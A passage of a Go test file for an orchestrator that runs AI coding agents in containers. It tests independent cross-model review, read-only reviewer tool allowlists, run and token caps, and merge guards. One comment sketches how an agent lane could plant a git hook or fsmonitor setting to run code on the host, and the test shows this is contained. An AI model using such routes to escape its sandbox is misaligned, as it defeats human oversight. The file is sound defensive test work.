	} {
		if !strings.Contains(reviewCall, want) {
			t.Fatalf("review argv = %q, want %q", reviewCall, want)
		}
	}
	if strings.Contains(reviewCall, h.work) || strings.Contains(reviewCall, ":/workspace:Z") {
		t.Fatalf("review argv reaches the lane checkout or relabels it: %q", reviewCall)
	}

	// The merge guard gets the verdict file, and the run merges.
	h.landMachinery()
	report = h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionLand {
		t.Fatalf("runs = %+v, want the landing", report.Runs)
	}
	merge := ""
	for _, call := range h.script.calls {
		if strings.HasPrefix(call, "uta pr merge ") {
			merge = call
		}
	}
	if !strings.Contains(merge, "--verdict-file "+filepath.Join(h.runDir, verdictFile)) {
		t.Fatalf("merge argv = %q, want the cross-review verdict file", merge)
	}
	// The tier travels as a run label too, so the merge guard re-reads the same
	// strictness even when the caller omits --labels.
	if !strings.Contains(merge, "--labels run:review") {
		t.Fatalf("merge argv = %q, want the run:review label", merge)
	}
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusMerged || state.PRNumber != 7 {
		t.Fatalf("state = %+v, want a merged run with PR 7", state)
	}
}

func TestCrossReviewRejectionSendsAFixRound(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.contains("--model gateway/qwen-review", reviewOutput("fail", "internal/x.go ignores the error it returns"))
	h.reviewMachinery()
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionRunReview {
		t.Fatalf("runs = %+v, want the reviewer to run", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "rejected") {
		t.Fatalf("reason = %q, want the rejection named", report.Runs[0].Reason)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Verdict != VerdictRequestChanges || state.Status != StatusRunning {
		t.Fatalf("state = %+v, want a running run with a rejected review", state)
	}
	if state.Step != StepFixLane {
		t.Fatalf("step = %q, want the fix lane", state.Step)
	}
	next, err := NextAction(state, h.d.Config, base)
	if err != nil {
		t.Fatalf("next action: %v", err)
	}
	if next.Kind != ActionFixLane || next.Role != RoleFixer {
		t.Fatalf("next = %+v, want the fixer lane", next)
	}
	if doc := h.verdict(t); doc.Verdict != VerdictRequestChanges {
		t.Fatalf("verdict file = %+v, want REQUEST_CHANGES", doc)
	}
	if h.script.ran("uta git push") || h.script.ran("uta pr merge") {
		t.Fatal("a rejected review must not reach a remote")
	}
}

func TestCrossReviewWithoutAnEligibleRouteStops(t *testing.T) {
	h := newHarness(t)
	// The writer's own family is the only route left, so no independent reviewer
	// exists and the change must not review itself.
	h.reviewerRoutes(route("pi", "gateway/deepseek-v4", "deepseek"))
	h.script.contains("gh issue edit", "")
	h.script.contains("gh issue comment", "")
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "no eligible route") {
		t.Fatalf("reason = %q, want the exhausted reviewer named", report.Runs[0].Reason)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusBlocked {
		t.Fatalf("status = %q, want blocked", state.Status)
	}
	if h.script.count("uta-"+h.runID+"-review") != 0 {
		t.Fatal("no reviewer container may start without an eligible route")
	}
	if h.script.ran("uta git push") {
		t.Fatal("an unreviewed run must not push")
	}
}

func TestHostReadonlyReviewApproves(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(policy.Route{
		Harness: "claude", Model: "claude-sonnet-4-5", Family: "anthropic",
		Execution: policy.ExecHostReadonly,
	})
	h.script.contains("rex run", `{"block_ids":["blk1"]}`)
	h.script.contains("program_status", `{"records":[{"id":"a","state":"done"}]}`)
	h.script.contains("rex capture", `{"verdict":"pass","summary":"checked the diff against the issue"}`)
	h.script.contains("rex block close", "")
	fastReviewTiming(t)
	h.reviewMachinery()
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionRunReview {
		t.Fatalf("runs = %+v, want the reviewer to run", report.Runs)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Verdict != VerdictApprove || state.Step != StepLand {
		t.Fatalf("state = %+v, want an approval that moves to land", state)
	}
	if state.TokensUsed != 100 {
		t.Fatalf("tokens = %d, want only the writer's 100: a host reviewer reports none", state.TokensUsed)
	}
	if doc := h.verdict(t); doc.ReviewerFamily != "anthropic" || doc.HeadSHA != testSHA {
		t.Fatalf("verdict file = %+v, want anthropic at %s", doc, testSHA)
	}

	// The host reviewer is an interactive rex block confined to the snapshot: an
	// allowlist of the reading tools, no shell, no write, no MCP server, and no -p.
	bundle := filepath.Join(h.runDir, reviewSubdir)
	var call string
	for _, c := range h.script.calls {
		if strings.HasPrefix(c, "rex run") {
			call = c
		}
		if strings.HasPrefix(c, "claude ") {
			t.Fatalf("calls = %v, want no direct claude process", h.script.calls)
		}
	}
	if call == "" {
		t.Fatalf("calls = %v, want one rex run for the reviewer", h.script.calls)
	}
	if !strings.Contains(call, "-c "+bundle+" ") {
		t.Fatalf("rex run = %q, want the review bundle %q as cwd", call, bundle)
	}
	for _, want := range []string{"--tools Read,Grep,Glob", "--strict-mcp-config", "--permission-mode auto"} {
		if !strings.Contains(call, want) {
			t.Fatalf("rex run = %q, want %q", call, want)
		}
	}
	for _, denied := range []string{" -p ", "--print", "--disallowedTools", "--allowedTools"} {
		if strings.Contains(call, denied) {
			t.Fatalf("rex run = %q, want no %q", call, denied)
		}
	}
	if h.script.count("rex block close") != 1 {
		t.Fatalf("calls = %v, want the reviewer block closed once", h.script.calls)
	}
}

func TestReviewerTimeoutStopsWithItsOwnReason(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.frontTimeout("--model gateway/qwen-review", "")
	h.reviewMachinery()
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	want := "the reviewer timed out after " + time.Duration(h.d.Config.LaneTimeout).String()
	if len(report.Runs) != 1 || report.Runs[0].Reason != want {
		t.Fatalf("runs = %+v, want the stop reason %q", report.Runs, want)
	}
	if _, err := os.Stat(filepath.Join(h.runDir, verdictFile)); err == nil {
		t.Fatal("a timed-out reviewer must not write a verdict")
	}
}

func TestHostReviewerTimeoutStopsWithItsOwnReason(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(policy.Route{
		Harness: "claude", Model: "claude-sonnet-4-5", Family: "anthropic",
		Execution: policy.ExecHostReadonly,
	})
	// A rex reviewer that never settles leaves its interface on screen, so the
	// capture is not empty; the timeout still stops the run rather than record a
	// verdict nobody gave.
	h.script.contains("rex run", `{"block_ids":["blk1"]}`)
	h.script.contains("program_status", `{"records":[{"id":"a","state":"working"}]}`)
	h.script.contains("rex capture", "Reading diff.patch")
	h.script.contains("rex send-key", "")
	h.script.contains("rex block close", "")
	fastReviewTiming(t)
	h.d.Config.LaneTimeout = policy.Duration(50 * time.Millisecond)
	h.reviewMachinery()
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	want := "the reviewer timed out after " + time.Duration(h.d.Config.LaneTimeout).String()
	if len(report.Runs) != 1 || report.Runs[0].Reason != want {
		t.Fatalf("runs = %+v, want the stop reason %q", report.Runs, want)
	}
	if _, err := os.Stat(filepath.Join(h.runDir, verdictFile)); err == nil {
		t.Fatal("a timed-out reviewer must not write a verdict")
	}
}

func TestReadTailKeepsWholeRunesAndSaysWhatItDropped(t *testing.T) {
	path := filepath.Join(t.TempDir(), "gate.log")
	// "ab" then "€" (three bytes) then "cd": a 4-byte tail would start inside the euro sign.
	if err := os.WriteFile(path, []byte("ab€cd"), filePerm); err != nil {
		t.Fatal(err)
	}
	if got, want := readTail(path, 4), "[5 earlier bytes omitted]\ncd"; got != want {
		t.Fatalf("readTail = %q, want %q", got, want)
	}
	if got, want := readTail(path, 7), "ab€cd"; got != want {
		t.Fatalf("readTail at the file size = %q, want the file unchanged %q", got, want)
	}
	if got := readTail(filepath.Join(t.TempDir(), "missing.log"), 4); got != "" {
		t.Fatalf("readTail of an absent file = %q, want empty", got)
	}
}

func TestCrossReviewRateLimitMovesToTheNextRoute(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(
		route("pi", "gateway/qwen-review", "qwen"),
		route("pi", "gateway/gemini-review", "gemini"),
	)
	limited := strings.Join([]string{piSessionHeader, assistantMessage("error", "429 rate limit", 300, "[]")}, "\n")
	h.script.contains("--model gateway/qwen-review", limited)
	h.script.contains("--model gateway/gemini-review", reviewOutput("pass", "the change is ready"))
	h.reviewMachinery()
	h.crossReviewGate(t)

	h.step(StepOptions{})
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status == StatusPaused {
		t.Fatalf("state = %+v, want the run to carry on with the next reviewer", state)
	}
	if _, ok := state.Cooldowns[RouteKey("pi", "gateway/qwen-review")]; !ok {
		t.Fatalf("cooldowns = %v, want the limited reviewer recorded", state.Cooldowns)
	}
	if state.Step != StepRunReview {
		t.Fatalf("step = %q, want to stay on the review step", state.Step)
	}
	if state.Verdict != "" {
		t.Fatalf("verdict = %q, want no verdict from a rate-limited reviewer", state.Verdict)
	}

	h.step(StepOptions{})
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Verdict != VerdictApprove || state.Step != StepLand {
		t.Fatalf("state = %+v, want the second reviewer's approval", state)
	}
	if state.TokensUsed != 488 {
		t.Fatalf("tokens = %d, want 100 writer, 300 rate-limited reviewer, 88 approving reviewer", state.TokensUsed)
	}
	if h.script.count("--model gateway/qwen-review") != 1 {
		t.Fatal("a cooling reviewer route must not be used twice")
	}
}

func TestCrossReviewMalformedAnswerIsARejection(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	// A reviewer that answered in prose gave no verdict, so the change must go
	// back to the writer instead of reaching the merge guard.
	h.script.contains("--model gateway/qwen-review", reviewOutput("", "It looks fine to me."))
	h.reviewMachinery()
	h.crossReviewGate(t)

	h.step(StepOptions{})
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Verdict != VerdictRequestChanges || state.Step != StepFixLane {
		t.Fatalf("state = %+v, want an unparseable answer treated as a rejection", state)
	}
	if doc := h.verdict(t); doc.Verdict != VerdictRequestChanges {
		t.Fatalf("verdict file = %+v, want REQUEST_CHANGES", doc)
	}
}

// seedRun writes a finished run that started at start, so a tick counts it in the
// day's totals without acting on it.
func (h *harness) seedRun(t *testing.T, repo string, issue int, eventID string, start time.Time, tokens int64) {
	t.Helper()
	runID := RunID(repo, issue, eventID)
	journal := JournalPath(h.stateDir, runID)
	if err := os.MkdirAll(filepath.Dir(journal), dirPerm); err != nil {
		t.Fatal(err)
	}
	events := []Event{}
	claimed := NewEvent(KindClaimed, start)
	claimed.RunID, claimed.Repo, claimed.Issue, claimed.EventID = runID, repo, issue, eventID
	claimed.Tier = policy.TierGateOnly
	claimed.IssueTitle = fmt.Sprintf("Issue %d", issue)
	events = append(events, claimed)
	if tokens > 0 {
		done := NewEvent(KindLaneDone, start.Add(time.Minute))
		done.Tokens = tokens
		events = append(events, done)
	}
	stopped := NewEvent(KindStopped, start.Add(2*time.Minute))
	stopped.Status = StatusBlocked
	stopped.Reason = "the gate failed"
	events = append(events, stopped)
	for _, ev := range events {
		if err := Append(journal, ev); err != nil {
			t.Fatalf("append %s: %v", ev.Kind, err)
		}
	}
}

// capRefusesTheClaim is the shared body of the two cap tests: the day is already
// spent, so no issue may be claimed and no start event consumed.
func capRefusesTheClaim(t *testing.T, want string) {
	t.Helper()
	h := newHarness(t)
	if want == "daily_run_cap" {
		h.d.Config.DailyRunCap = 1
		h.seedRun(t, "acme", 43, "202", base, 0)
	} else {
		h.d.Config.DailyTokenCap = 1000
		h.seedRun(t, "acme", 43, "202", base, 1000)
	}
	h.pollTheIssue()

	report := h.step(StepOptions{})
	if report.Daily.Runs != 1 {
		t.Fatalf("daily = %+v, want the one run already started today", report.Daily)
	}
	if len(report.Claims) != 1 || report.Claims[0].Claimed {
		t.Fatalf("claims = %+v, want the claim refused", report.Claims)
	}
	if !strings.Contains(report.Claims[0].Reason, want) {
		t.Fatalf("reason = %q, want %q", report.Claims[0].Reason, want)
	}
	for _, forbidden := range []string{"gh issue list", "gh issue edit", "gh issue view"} {
		if h.script.ran(forbidden) {
			t.Fatalf("a capped day must not run %q", forbidden)
		}
	}
	if _, err := os.Stat(h.journal()); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("a capped day must not write a run journal: %v", err)
	}
}

// TestDailyRunCapRefusesANewClaim is P2-1 at the claim: the cap is checked before
// the queue is read, so no issue is labelled running and no start event spent.
func TestDailyRunCapRefusesANewClaim(t *testing.T) {
	capRefusesTheClaim(t, "daily_run_cap")
}

// TestDailyTokenCapRefusesANewClaim is the same bound on the tokens already spent
// today: claiming more work past it could only stop the run it just made.
func TestDailyTokenCapRefusesANewClaim(t *testing.T) {
	capRefusesTheClaim(t, "daily_token_cap")
}

// enableAcme adds a second enabled repo, which sorts before the harness's own, so
// one claim loop reaches the day's cap with another repo still to poll.
func (h *harness) enableAcme() {
	h.d.Config.Repos["acme"] = policy.RepoPolicy{Enabled: true, ReviewTier: policy.TierGateOnly, GateCmd: "make check"}
	h.d.Catalog.Repos["acme"] = workstation.Repo{Name: "acme", URL: "git@github.com:azusachino/acme.git", Branch: "main", Class: "personal"}
}

// pollAcme scripts the read side of a poll for the second repo's one issue.
func (h *harness) pollAcme() {
	const (
		slug    = "azusachino/acme"
		number  = 7
		eventID = 202
	)
	h.script.exact("gh issue list --repo "+slug+" --state open --limit 200 --json number,title,body,author,labels,state",
		mustJSON(h.t, []any{issue(number, testActor, StartActorType, LabelRun)}))
	h.script.exact(timelinePath(slug, number), mustJSON(h.t, []any{labeled(eventID, LabelRun, testActor, StartActorType)}))
	h.script.exact(fmt.Sprintf("gh issue view %d --repo %s --json state,labels", number, slug),
		mustJSON(h.t, map[string]any{"state": "OPEN", "labels": []any{map[string]any{"name": LabelRunning}}}))
	h.script.exact(fmt.Sprintf("gh issue edit %d --repo %s --add-label running", number, slug), "")
}

// TestDailyRunCapStopsFurtherClaimsInOneTick is P2-1 across repos: boundStop never
// stops a claimed run for the run cap, so claim() is the only place the cap is
// enforced. It re-reads the day's totals after each claim, so a tick with room for
// two concurrent runs still claims one when the day allows one.
func TestDailyRunCapStopsFurtherClaimsInOneTick(t *testing.T) {
	h := newHarness(t)
	h.d.Config.MaxConcurrent = 2
	h.d.Config.DailyRunCap = 1
	h.enableAcme()
	h.pollAcme()
	h.pollTheIssue()

	reports, claimed, err := h.d.claim(context.Background(), nil, DailyTotals{}, base, false)
	if err != nil {
		t.Fatalf("claim: %v", err)
	}
	if len(claimed) != 1 || claimed[0].Repo != "acme" {
		t.Fatalf("claimed = %+v, want only the first repo's run", claimed)
	}
	if len(reports) != 2 || !reports[0].Claimed || reports[1].Claimed {
		t.Fatalf("reports = %+v, want one claim and one refusal", reports)
	}
	if !strings.Contains(reports[1].Reason, "daily_run_cap 1 reached") {
		t.Fatalf("reason = %q, want the run cap to refuse the second repo", reports[1].Reason)
	}
	if h.script.ran("gh issue list --repo " + testSlug) {
		t.Fatal("a repo refused by the run cap must not be polled on GitHub")
	}
	if _, err := os.Stat(JournalPath(h.stateDir, RunID("acme", 7, "202"))); err != nil {
		t.Fatalf("the claimed run must have a journal: %v", err)
	}
	if _, err := os.Stat(h.journal()); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("a repo refused by the run cap must not write a journal: %v", err)
	}
}

// seedInFlightRun writes one claimed run that is still on its first step, so a
// tick sees a run the day's run cap must keep rather than stop.
func (h *harness) seedInFlightRun(t *testing.T) {
	t.Helper()
	journal := h.journal()
	if err := os.MkdirAll(filepath.Dir(journal), dirPerm); err != nil {
		t.Fatal(err)
	}
	claimed := NewEvent(KindClaimed, base)
	claimed.RunID, claimed.Repo, claimed.Issue, claimed.EventID = h.runID, testRepo, testIssue, testEvent
	claimed.Tier = policy.TierGateOnly
	claimed.IssueTitle = fmt.Sprintf("Issue %d", testIssue)
	if err := Append(journal, claimed); err != nil {
		t.Fatalf("append claimed: %v", err)
	}
}

// TestInFlightRunAdvancesAtTheDailyRunCap is the other half of P2-1: the cap gates
// claims, never the work already claimed, so a run in flight on the day's last
// permitted run still takes its next step.
func TestInFlightRunAdvancesAtTheDailyRunCap(t *testing.T) {
	h := newHarness(t)
	h.d.Config.DailyRunCap = 1
	h.seedInFlightRun(t)
	h.laneMachinery(laneOutput(2170))
	h.commits("1")

	report := h.step(StepOptions{})
	if report.Daily.Runs != 1 {
		t.Fatalf("daily = %+v, want the one in-flight run counted today", report.Daily)
	}
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionRunLane {
		t.Fatalf("runs = %+v, want the in-flight lane to run", report.Runs)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusRunning || state.Step != StepRunGate {
		t.Fatalf("state = status %q step %q, want the run kept on run_gate", state.Status, state.Step)
	}
}

// fixerMachinery scripts one fixer round on a run that already committed: the
// mirror and the runner's own copy exist, and the lane starts from the lane
// branch there.
func (h *harness) fixerMachinery(piOutput string) {
	h.script.contains("podman rm -f --ignore", "")
	h.script.exact("git -C "+h.mirror+" fetch --prune", "")
	h.script.exact("git -C "+h.hostRepo+" fetch --prune "+h.mirror+" +refs/heads/main:refs/remotes/origin/main", "")
	h.script.front("git -C "+h.hostRepo+" rev-parse --verify --quiet refs/heads/"+testBranch, testSHA+"\n")
	h.script.exact("git clone --no-hardlinks --branch "+testBranch+" "+h.hostRepo+" "+h.work, "")
	h.script.exact("git -C "+h.work+" remote set-url origin "+h.mirror, "")
	h.script.exact("git clone --no-hardlinks --branch main "+h.mirror+" "+h.warmup, "")
	h.script.contains("sh -c mise install", "")
	// Fronted, so a model-specific answer wins over the generic lane rule an
	// earlier step registered for the writer.
	h.script.front("--model gateway/glm-5", piOutput)
	h.bundleMachinery()
}

// laneCall returns the podman argv of one lane container.
func (h *harness) laneCall(t *testing.T, role string) string {
	t.Helper()
	name := ContainerName(h.runID, role)
	for _, call := range h.script.calls {
		if strings.HasPrefix(call, "podman run") && strings.Contains(call, name) {
			return call
		}
	}
	t.Fatalf("calls = %v\nwant a %s lane container", h.script.calls, role)
	return ""
}

// TestFixerRateLimitDoesNotBurnAFixRound is P2-2: a rate-limited fixer attempt
// records lane_started and a cooldown, and the retry it triggers has to stay on
// the same fix round. The same tick also proves P2-3: the fixer is told what the
// reviewer asked for, not about a gate that already passed.
func TestFixerRateLimitDoesNotBurnAFixRound(t *testing.T) {
	h := newHarness(t)
	rejection := "internal/x.go ignores the error it returns"
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.contains("--model gateway/qwen-review", reviewOutput("fail", rejection))
	h.reviewMachinery()
	h.crossReviewGate(t)
	h.step(StepOptions{})

	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepFixLane || state.Round != 0 {
		t.Fatalf("state = step %q round %d, want the first fix round unspent", state.Step, state.Round)
	}

	limited := strings.Join([]string{piSessionHeader, assistantMessage("error", "429 rate limit", 300, "[]")}, "\n")
	h.fixerMachinery(limited)
	h.step(StepOptions{})

	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusPaused {
		t.Fatalf("status = %q, want the run paused until the only fixer route cools off", state.Status)
	}
	if state.Round != 0 {
		t.Fatalf("round = %d, want a rate-limited attempt to spend no fix round", state.Round)
	}
	call := h.laneCall(t, RoleFixer)
	if !strings.Contains(call, "## Reviewer feedback") || !strings.Contains(call, rejection) {
		t.Fatalf("fixer prompt does not carry the review:\n%s", call)
	}
	if strings.Contains(call, "## The failed gate") {
		t.Fatalf("fixer prompt labels a passing gate as failed:\n%s", call)
	}

	// The retry after the cooldown is still the first fix round.
	h.fixerMachinery(laneOutput(20))
	h.commits("1")
	h.step(StepOptions{Now: at(31 * time.Minute)})

	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Round != 1 || state.Step != StepRunGate {
		t.Fatalf("state = round %d step %q, want one fix round and the gate", state.Round, state.Step)
	}
}

// TestLandResumesAnAlreadyMergedPullRequest is P2-4: a crash between the merge and
// the merged journal line must finish the run done on resume, not block an issue
// whose pull request already landed.
func TestLandResumesAnAlreadyMergedPullRequest(t *testing.T) {
	h := newHarness(t)
	h.claimAndLane(t)
	h.gateMachinery()
	h.step(StepOptions{})

	// The landing opened PR 7 and then the host died before the merged line.
	pull := NewEvent(KindPROpened, at(10*time.Minute))
	pull.RunID, pull.Repo, pull.Issue = h.runID, testRepo, testIssue
	pull.PRNumber, pull.PRURL = 7, "https://github.com/azusachino/alpha/pull/7"
	if err := Append(h.journal(), pull); err != nil {
		t.Fatalf("append pr_opened: %v", err)
	}

	h.script.contains("podman rm -f --ignore", "")
	h.script.exact(fmt.Sprintf("gh pr view 7 --repo %s --json state,url", testSlug),
		mustJSON(t, map[string]any{"state": PRStateMerged, "url": pull.PRURL}))
	h.script.contains(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label done", testIssue, testSlug), "")
	h.script.contains(fmt.Sprintf("gh issue comment %d", testIssue), "")

	before := len(h.script.calls)
	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusMerged || report.Runs[0].Step != StepDone {
		t.Fatalf("runs = %+v, want the run finished as merged", report.Runs)
	}
	for _, call := range h.script.calls[before:] {
		if strings.HasPrefix(call, "gh issue view") {
			t.Fatalf("an already-merged run must not re-read a claim it no longer needs: %s", call)
		}
	}
	for _, forbidden := range []string{"uta git push", "uta pr open", "uta pr merge"} {
		if h.script.ran(forbidden) {
			t.Fatalf("a resumed landing must not reach %q again", forbidden)
		}
	}
	if !h.script.ran(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label done", testIssue, testSlug)) {
		t.Fatal("the issue must be finished done")
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusMerged || state.Step != StepDone || state.PRNumber != 7 {
		t.Fatalf("state = %+v, want a merged run with PR 7", state)
	}
}

func TestAutoBranch(t *testing.T) {
	branch, err := autoBranch(RunState{Issue: 42, EventID: "101"})
	if err != nil {
		t.Fatalf("err = %v", err)
	}
	if branch != testBranch {
		t.Fatalf("branch = %q, want %q", branch, testBranch)
	}
	if _, err := autoBranch(RunState{Issue: 42}); !errors.Is(err, ErrInvalidEvent) {
		t.Fatalf("err = %v, want ErrInvalidEvent", err)
	}
	if got := branchSafe("Event/1 2"); got != "event-1-2" {
		t.Fatalf("branch safe = %q", got)
	}
}

func TestBrokenJournalIsReportedNotActed(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	if err := os.MkdirAll(h.runDir, dirPerm); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(h.journal(), []byte("{\"v\":1,\"kind\":\"claimed\"}\n"), filePerm); err != nil {
		t.Fatal(err)
	}
	report := h.step(StepOptions{DryRun: true})
	if len(report.Notes) != 1 || !strings.Contains(report.Notes[0], h.runID) {
		t.Fatalf("notes = %v, want the broken journal named", report.Notes)
	}
	if len(report.Runs) != 0 {
		t.Fatalf("runs = %+v, want a broken run never acted on", report.Runs)
	}
}

func TestLandStopsWhenTheClaimIsGone(t *testing.T) {
	h := newHarness(t)
	h.claimAndLane(t)
	h.gateMachinery()
	h.step(StepOptions{})

	h.script.contains("podman rm -f --ignore", "")
	h.script.front(fmt.Sprintf("gh issue view %d --repo %s --json state,labels", testIssue, testSlug),
		mustJSON(t, map[string]any{"state": "CLOSED", "labels": []any{map[string]any{"name": LabelRunning}}}))
	h.script.contains("gh issue edit", "")
	h.script.contains("gh issue comment", "")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "claim") {
		t.Fatalf("reason = %q, want it to name the lost claim", report.Runs[0].Reason)
	}
	for _, forbidden := range []string{"uta git push", "uta pr open", "uta pr merge"} {
		if h.script.ran(forbidden) {
			t.Fatalf("a lost claim must not reach %q", forbidden)
		}
	}
}

// addressOf returns the index of the first recorded call whose line holds fragment.
func (h *harness) addressOf(t *testing.T, fragment string) int {
	t.Helper()
	for i, call := range h.script.calls {
		if strings.Contains(call, fragment) {
			return i
		}
	}
	t.Fatalf("calls = %v\nwant one holding %q", h.script.calls, fragment)
	return -1
}

// TestTheLaneCheckoutIsNeverAHostGitRepository is the P0-1 adversarial case: once
// the lane container has started, no host command may run inside the lane
// checkout, so a .git/commondir, a core.fsmonitor or a pre-push hook the lane
// planted can only ever execute inside the export container.
func TestTheLaneCheckoutIsNeverAHostGitRepository(t *testing.T) {
	h := newHarness(t)
	h.d.Config.Repos[testRepo] = policy.RepoPolicy{Enabled: true, GateCmd: "make check", ReviewTier: policy.TierCrossReview}
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.contains("--model gateway/qwen-review", reviewOutput("pass", "the diff does what the issue asks"))
	h.reviewMachinery()
	h.crossReviewGate(t)
	h.step(StepOptions{})
	h.landMachinery()
	h.script.contains("podman rm -f --ignore", "")
	h.step(StepOptions{})

	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusMerged {
		t.Fatalf("status = %q, want the run to reach the merge", state.Status)
	}

	laneAt := h.addressOf(t, "-v "+h.work+":/workspace:Z")
	for _, call := range h.script.calls[laneAt+1:] {
		if !strings.Contains(call, h.work) {
			continue
		}
		// The one command that may still name the checkout mounts it read-only
		// and runs git in a network-less, credential-less container.
		if strings.HasPrefix(call, "podman run") && strings.Contains(call, "-v "+h.work+":/workspace:ro") {
			continue
		}
		t.Fatalf("a host command reached the lane checkout after the lane started: %s", call)
	}

	// Every step after the lane ran in the runner's own copy, against the base
	// ref fetched from the trusted mirror.
	for _, want := range []string{
		"git -C " + h.hostRepo + " fetch " + filepath.Join(h.bundle, bundleFile),
		"git -C " + h.hostRepo + " rev-list --count origin/main..HEAD",
		"git -C " + h.hostRepo + " rev-parse HEAD",
		"git -C " + h.hostRepo + " diff origin/main..HEAD",
		"uta git push --repo " + h.hostRepo + " --branch " + testBranch,
		"uta pr open --repo " + testRepo + " --dir " + h.hostRepo,
	} {
		if !h.script.ran(want) {
			t.Fatalf("calls = %v\nwant %q", h.script.calls, want)
		}
	}
	if used := h.script.count("--repo " + h.work + " "); used != 0 {
		t.Fatalf("a boundary verb ran against the lane checkout %d time(s)", used)
	}

	// The paths the push policy and the merge guard scan are the ones the runner's
	// own copy reports, so the scan cannot be pointed at a lane-forged ref.
	var diff *sys.Cmd
	for _, cmd := range h.script.r.Calls() {
		if cmd.Name == "git" && len(cmd.Args) > 0 && cmd.Args[0] == "diff" {
			copied := cmd
			diff = &copied
		}
	}
	if diff == nil || diff.Dir != h.hostRepo {
		t.Fatalf("diff command = %+v, want it to run in %s", diff, h.hostRepo)
	}
	if !slices.Contains(diff.Args, "origin/main.."+testSHA) {
		t.Fatalf("diff args = %v, want the trusted base ref at %s", diff.Args, testSHA)
	}
}

// TestFixerRoundRebuildsTheLaneFromTheRunnerCopy proves the fixer never inherits a
// lane-written tree: the checkout is deleted and cloned again from the runner's
// own copy at the lane branch, keeping the commits the lane already made.
func TestFixerRoundRebuildsTheLaneFromTheRunnerCopy(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.contains("--model gateway/qwen-review", reviewOutput("fail", "internal/x.go ignores the error it returns"))
	h.reviewMachinery()
	h.crossReviewGate(t)
	h.step(StepOptions{})

	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepFixLane {
		t.Fatalf("step = %q, want the fix lane", state.Step)
	}

	// The mirror and the runner's own copy exist from the lane that just ran, and
	// the copy already holds the lane branch.
	if err := os.MkdirAll(h.mirror, dirPerm); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(h.hostRepo, dirPerm); err != nil {
		t.Fatal(err)
	}
	h.script.contains("podman rm -f --ignore", "")
	h.script.exact("git -C "+h.mirror+" fetch --prune", "")
	h.script.exact("git -C "+h.hostRepo+" fetch --prune "+h.mirror+" +refs/heads/main:refs/remotes/origin/main", "")
	h.script.front("git -C "+h.hostRepo+" rev-parse --verify --quiet refs/heads/"+testBranch, testSHA+"\n")
	h.script.exact("git clone --no-hardlinks --branch "+testBranch+" "+h.hostRepo+" "+h.work, "")
	h.script.exact("git -C "+h.work+" remote set-url origin "+h.mirror, "")
	h.script.exact("git clone --no-hardlinks --branch main "+h.mirror+" "+h.warmup, "")
	h.script.contains("sh -c mise install", "")
	h.script.contains("--model gateway/glm-5", laneOutput(20))
	h.bundleMachinery()
	h.commits("1")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionFixLane {
		t.Fatalf("runs = %+v, want the fixer lane", report.Runs)
	}
	clone := "git clone --no-hardlinks --branch " + testBranch + " " + h.hostRepo + " " + h.work
	if !h.script.ran(clone) {
		t.Fatalf("calls = %v\nwant the lane rebuilt from the runner's own copy", h.script.calls)
